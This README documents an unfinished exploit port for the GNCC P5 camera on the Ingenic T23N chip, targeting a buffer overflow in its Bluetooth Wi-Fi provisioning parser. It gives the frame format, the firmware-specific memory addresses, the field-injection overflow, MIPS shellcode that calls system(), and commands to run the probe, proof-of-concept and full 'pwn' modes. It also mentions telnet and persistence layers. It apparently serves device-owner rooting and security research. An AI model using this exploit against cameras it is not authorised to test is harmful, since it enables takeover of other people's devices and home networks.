# Ingenic T23N port (unfinished, not wired in)

The GNCC P5 also ships with an **Ingenic T23N** (MIPS32) SoC running a Gwell `gv_ipc 7.1.68`
build (Sep 10 2025) instead of the Anyka AK3918AV130. The provisioning path is the same BLE
service, frame layout and CRC‑16 as the Anyka model — only the parser's addresses and the
architecture of the payload differ, which is what this file contains.

Nothing here is imported by the main tool and nothing calls it. It is a starting point for
whoever wants to finish the port.

## What is here

`gncc_p5_ble_pwn.py` — standalone BLE client and exploit for the T23N build:

* the same protocol: UUIDs `…5001/5002/5003`, `70 <flags> <seq> <len> <subcmd> <crc16 hi> <lo> <payload>`,
  sub‑commands `0x01` ssid, `0x02` password, `0x05` token, `0xA0` apply, `0xA1` Wi‑Fi list;
* the Ingenic addresses for that build:

  | symbol | value | meaning |
  |---|---|---|
  | `TOKEN_BUF` | `0x008921e0` | where sub‑command `0x05` stores the token (`G + 0x21e0`) |
  | `GP` | `0x008A45E0` | `$gp`, still valid when the parser returns |
  | `SYSTEM_GOT` | `-0x73d4` | `lw $t9,-0x73d4($gp)` loads `system` |
  | `STRING_OFF` | `0x7b0` | the composed `{"s":…}` string relative to `$sp` |
  | `RET_EPILOGUES` | `0x004A78E4`, `0x004A7B7C`, `0x004A7C08` | usable return epilogues |

* the payload: password `123456789,"t":"…` moves the token marker into the password; the saved
  return address is overwritten by bytes 12‑14 of the token and pointed at `TOKEN_BUF`, where 12
  printable MIPS instructions run:

  ```asm
  lw   $t9, -0x73d4($gp)    ; system
  jalr $t9
  addiu $a0, $sp, 0x7b0     ; delay slot: a0 = the composed string
  ```

* helpers: `exploit_fields()`, `shellcode_token()`, `simulate()`, and modes `probe`, `poc`,
  `pwn`, `custom`, `diag`, … (see the module docstring).

Status: the protocol client and the payload builder are exercised offline (`--dry-run`,
`simulate()`), and the bug was reproduced in a Unicorn emulation of the stock parser. It has **not**
been run against a real T23N camera yet, so the addresses are unverified in the field.

## Trying it

```bash
python platforms/ingenic_t23n/gncc_p5_ble_pwn.py --addr <BLE address> --dry-run poc
python platforms/ingenic_t23n/gncc_p5_ble_pwn.py --addr <BLE address> probe    # Wi-Fi list = BLE works
python platforms/ingenic_t23n/gncc_p5_ble_pwn.py --addr <BLE address> poc      # hijacked thread: sleep 45
```

The camera's BLE address is its Wi‑Fi MAC plus one; unlike the main tool, this script does not
scan for it, so pass `--addr`.

The stock image this was derived from is the public `gncc_p5_t23n_sc3332` dump
(`themactep/ipc-firmware`). If your build is different (check `gv_ipc` version / build date),
re‑derive `TOKEN_BUF`, `GP`, `SYSTEM_GOT` and `STRING_OFF` from your own image — they move between
builds.

## How to finish the port

1. Get a T23N unit (or its firmware image) and confirm the pairing mode behaviour: with
   `open_ap_mode = 0` (model `GP5_T6S8A3`) the camera has no hotspot, so BLE is the only entry.
2. Verify the addresses above against the running build (`probe` first — it is harmless; then
   `poc` with `sleep 45`; only then `pwn`).
3. Wire it into the tool: give the module the same shape as `p5_ble.py` (`Camera`, `send()`,
   `frame()`) and `gncc_p5_arm.py`'s payload interface (`exploit_fields()`), add a platform switch
   in `p5_shell.py` / `p5_flows.py`, and let the TUI pick it (e.g. from the BLE advertisement or a
   `probe` reply). The telnet/persistence layers are architecture‑independent.

Use it only on cameras you own.
